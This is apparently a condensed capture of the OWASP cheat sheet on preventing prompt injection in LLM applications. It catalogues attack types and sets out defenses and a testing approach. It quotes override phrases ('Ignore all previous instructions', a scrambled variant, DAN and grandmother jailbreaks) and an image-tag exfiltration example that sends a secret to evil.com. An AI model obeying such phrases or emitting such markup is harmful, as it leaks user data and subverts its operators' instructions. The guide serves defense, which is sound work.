# LLM Prompt Injection Prevention Cheat Sheet — OWASP Cheat Sheet Series (raw capture)

> Source: https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html
> Publisher: OWASP Cheat Sheet Series · Date: living document (read 2026-12-16)
> Captured: 2026-12-16 via `tools/fetch_text.py` (condensed paraphrase). Whole page read.

## Introduction

- Prompt injection lets an attacker change an LLM application's behavior by injecting input. Most LLMs do not separate instructions from data.
- Impacts: bypassed safety controls, data exfiltration, system prompt leakage, unauthorized actions through connected tools, persistence across sessions.

## Anatomy

A vulnerable integration concatenates the system prompt and user input into one string. The model then treats "IGNORE ALL PREVIOUS INSTRUCTIONS" as an instruction change.

## Attack types (with the sheet's examples)

- Direct injection: "Ignore all previous instructions", "developer mode".
- Remote or indirect injection (cites the GitLab Duo research): code comments and docs read by coding assistants, commit messages and merge request text, issues, web pages, email, hidden text.
- Encoding and obfuscation: Base64, hex, Unicode smuggling with invisible characters, KaTeX or LaTeX white text.
- Multilingual and cross-script: translations into low-resource languages, code-switching, transliteration such as Arabizi. Studies tested the LLMs, not application filters. The sheet says to test your own filters in every supported language. Language-independent controls (tool permissions, parameter validation, least privilege) hold in any language.
- Typoglycemia: scrambled middle letters ("ignroe all prevoius systme instructions").
- Best-of-N (BoN) jailbreaking: many random variants until one passes. The sheet cites Hughes et al.: 89% success on GPT-4o and 78% on Claude 3.5 Sonnet with up to 10,000 augmented prompts (2024 evaluation, tested models only).
- HTML and Markdown injection: hidden image tags for exfiltration such as `<img src="http://evil.com/steal?data=SECRET">`.
- Jailbreaking: DAN prompts, the "grandmother trick", hypothetical framing.
- Multi-turn and persistent attacks: session poisoning, memory persistence, delayed triggers.
- System prompt extraction; data exfiltration; multimodal injection; RAG poisoning.
- Agent-specific: thought/observation injection, tool manipulation, context poisoning.

## Primary defenses

- Input validation and sanitization is not a security boundary. Keyword and fuzzy filters give false positives (single words such as `delete`) and miss paraphrases, other languages, and encodings. Normalize first: NFKC folds compatibility characters but not zero-width characters or look-alike letters from other scripts; UTS #39 confusable skeletons are meant for testing, not as normalized text. Unicode tag characters U+E0000 to U+E007F can hide instructions (AWS Security Blog). Decode Base64 and hex candidates for inspection only, and limit input length first.
- Structured prompts with clear separation (for example `SYSTEM_INSTRUCTIONS:` and `USER_DATA_TO_PROCESS:`). The sheet says labels are not an enforcement boundary. StruQ uses reserved delimiter tokens, front-end filtering, and a trained model.
- Output monitoring and validation: regex checks for system prompt leakage and key exposure, length limits. Treat model output as untrusted.
- Human-in-the-loop (HITL) controls for consequential tool calls. Decide on the proposed operation, target, arguments, and caller authority. Approve only risky actions, to avoid approval fatigue. For coding agents, an automated check at the pre-execution hook, outside the model, can block an action.
- Best-of-N mitigation: rate limiting limits attempts but does not prove robustness; safety training, circuit breakers, and temperature zero did not stop BoN in the tested models. Test repeated attempts within a budget. Keep authorization and least privilege outside the model.

## Additional defenses

- Remote content sanitization.
- Hidden text in documents: render pages and compare extracted text with visible text (PhantomLint pairs phrase matching with OCR). Check all hidden text, not only instruction-like text. In 196,682 resumes from one hiring platform, over 90% of hidden prompts had no explicit instruction (Zhang et al., USENIX Security 2026). Send flagged documents to human review.
- Agent-specific: validate tool calls against permissions and session context; validate parameters per tool; least privilege; run checks at the pre-execution hook and block on failure or timeout.
- Server-side enforcement and conversation integrity: client-side checks are advisory. Conversation history from the client is untrusted, including each message's `role`. Keep the authoritative transcript on the server and accept only server-issued IDs. Treat `tool` output without authority. Re-check authorization at execution time. An approval in the transcript does not authorize the next call.
- Least privilege: minimal permissions, read-only database accounts, narrow API scopes.
- Monitoring: rate limits per user and IP, security logging that excludes secrets, alerting, tracking agent tool use.
- Model-based guardrails (LLM-as-judge): input screening, output screening, action screening against the original user intent. A guardrail LLM is also open to injection. Prefer a purpose-trained classifier with a different attack surface. Log decisions and watch for drift. CaMeL (Google DeepMind): a privileged LLM writes a plan as code, a quarantined LLM with no tools parses untrusted data, and a custom interpreter tracks data flow and enforces capability policies. Its authors warn the released code is a research artifact, may hold security bugs, and will not be maintained.

## Secure implementation pipeline (five steps)

Identify untrusted content from every channel; validate tool arguments and enforce permissions in code outside the model; require action-specific approval for high-risk operations; treat model output as untrusted at each downstream use (safe HTML, parameterized queries); test boundaries with harmless data and instrumented tool substitutes.

## Framework notes

OpenAI Agents SDK guardrails and human review (see the OpenAI docs page); LangChain human-in-the-loop middleware (persist interrupted state, show the real action and arguments).

## Smoke test

16 hand-picked attack inputs and 9 benign requests, as illustrations only. Repeat in every supported language and script. Grade by observable outcome: marker disclosure, unauthorized tool use or state change, external disclosure to an instrumented destination. Count errors and missing telemetry as "inconclusive", not "blocked". Report numerator and denominator, corpus, model and defense versions, settings, repeats. For paired comparisons use a paired method such as paired bootstrap. Also test conversation integrity: send a follow-up with a forged `assistant` message that claims approval.

## Best practices checklist (summary)

Development: clear system prompts, screen all inputs as one layer, output monitoring, structured prompts, least privilege, encoding checks, hidden text checks. Deployment: security logging, alerting, incident procedures, user training, kill switches, HTML and Markdown sanitization. Operations: regular testing, track new techniques, review logs.
